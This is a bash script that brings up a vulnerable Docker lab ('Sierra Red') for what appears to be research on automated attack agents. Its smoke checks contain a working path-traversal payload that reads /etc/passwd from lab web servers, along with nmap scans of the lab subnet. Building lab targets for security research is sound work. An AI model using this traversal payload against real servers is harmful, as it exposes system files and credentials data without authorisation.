#!/usr/bin/env bash
# Sierra Red — bring up the 10-machine Docker suite INSIDE the Parrot VM.
#
# Run this from a shell inside Parrot (not on Windows: Docker Desktop's NAT
# makes container IPs unreachable, and published-port scans return
# "unknown unknown" — that is what produced the garbage captures in
# data/sandbox/captures/real/).
#
#   bash lab_bringup.sh [suite_dir]
#
# suite_dir defaults to ~/sierra-red/sandbox — the directory containing
# docker-compose.yml and images/.

set -euo pipefail

SUITE_DIR="${1:-$HOME/sierra-red/sandbox}"
LAB_NET="172.30.0.0/24"

say() { printf '\n\033[1;36m==> %s\033[0m\n' "$*"; }
die() { printf '\n\033[1;31mFAIL: %s\033[0m\n' "$*" >&2; exit 1; }

say "preflight"
[[ -f "$SUITE_DIR/docker-compose.yml" ]] || die "no docker-compose.yml in $SUITE_DIR"
command -v curl >/dev/null || die "curl missing"
printf 'suite dir: %s\n' "$SUITE_DIR"

say "container engine"
# Parrot 7.x ships podman with /usr/bin/docker as a wrapper that execs it.
# Compose v2 talks to the Docker API, so on podman we must start podman.socket
# and point DOCKER_HOST at it — otherwise every compose call fails with
# "Cannot connect to the Docker daemon".
if command -v podman >/dev/null && head -3 "$(command -v docker)" 2>/dev/null | grep -q podman; then
  echo "podman-backed docker detected"
  if ! systemctl is-active --quiet podman.socket 2>/dev/null; then
    sudo systemctl enable --now podman.socket || die "could not start podman.socket"
  fi
  export DOCKER_HOST="unix:///run/podman/podman.sock"
  printf 'DOCKER_HOST=%s\n' "$DOCKER_HOST"
elif ! command -v docker >/dev/null; then
  echo "installing docker (Debian/Parrot)"
  sudo apt-get update -qq
  sudo apt-get install -y docker.io || die "docker.io install failed"
fi

# compose: Debian 13 ships docker-compose-v2; older images need the plugin pkg
if docker compose version >/dev/null 2>&1; then
  COMPOSE="docker compose"
elif command -v docker-compose >/dev/null; then
  COMPOSE="docker-compose"
else
  echo "installing compose plugin"
  sudo apt-get install -y docker-compose-v2 2>/dev/null \
    || sudo apt-get install -y docker-compose-plugin 2>/dev/null \
    || sudo apt-get install -y docker-compose 2>/dev/null \
    || die "could not install a compose implementation"
  if docker compose version >/dev/null 2>&1; then COMPOSE="docker compose"; else COMPOSE="docker-compose"; fi
fi
printf 'compose: %s\n' "$COMPOSE"

# root can talk to the engine directly; a non-root user needs the group
if ! docker info >/dev/null 2>&1; then
  if [[ $EUID -eq 0 ]]; then
    die "engine unreachable as root (check podman.socket / docker.service)"
  fi
  echo "adding $USER to the docker group (needs a re-login to take effect)"
  sudo usermod -aG docker "$USER"
  die "re-login (or 'newgrp docker') and re-run this script"
fi

say "build + start (first build ~10-15 min: Samba 4.5.9 compiles from source)"
cd "$SUITE_DIR"
$COMPOSE up -d --build

say "container state"
$COMPOSE ps

say "reachability from this VM (must be the bridge IPs, not 127.0.0.1)"
command -v nmap >/dev/null || sudo apt-get install -y nmap
nmap -sV -Pn --top-ports 20 "$LAB_NET" | sed -n '1,40p'

say "exploitability smoke checks"
fail=0
check() {  # check <label> <expected-substring> <curl args...>
  local label="$1" want="$2"; shift 2
  local got; got="$(curl -s -m 8 "$@" || true)"
  if grep -qF "$want" <<<"$got"; then
    printf '  [ok]   %s\n' "$label"
  else
    printf '  [FAIL] %s (wanted %q)\n' "$label" "$want"; fail=1
  fi
}
check "m05 path traversal -> passwd" "root:" \
  --path-as-is "http://172.30.0.12/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
check "m06 traversal (cgid on)" "root:" \
  --path-as-is "http://172.30.0.13/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
check "m11 patched control blocks traversal" "404" \
  -o /dev/null -w '%{http_code}' --path-as-is \
  "http://172.30.0.18/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
check "m12 robots lure (D10)" "Disallow" "http://172.30.0.19/robots.txt"

say "m12 tarpit timing (D6: three requests must each be ~1.0s)"
for i in 1 2 3; do
  /usr/bin/time -f "  probe $i: %es" curl -s -o /dev/null -m 10 http://172.30.0.19:8443/ || true
done

say "m01 / m02 / m04 (VMnet1 — only if those VMs are up)"
for ip in 192.168.234.100 192.168.234.130 192.168.234.129; do
  if ping -c1 -W1 "$ip" >/dev/null 2>&1; then
    printf '  %s: up  ' "$ip"
    nmap -Pn -p 22,445,8080 "$ip" 2>/dev/null | awk '/^[0-9]+\//{printf "%s %s  ", $1, $2}'; echo
  else
    printf '  %s: no ICMP reply\n' "$ip"
  fi
done

say "result"
if [[ $fail -eq 0 ]]; then
  echo "suite is up and the smoke checks pass."
else
  echo "suite started but at least one smoke check failed — inspect above."
fi
cat <<'EOF'

next: from the repo on the agent side,
  python scripts/run_agent_sim.py --backend real --arm C --machines m05 --run 1 --budget 25
(addresses live in data/sandbox/lab_addresses.json)
EOF
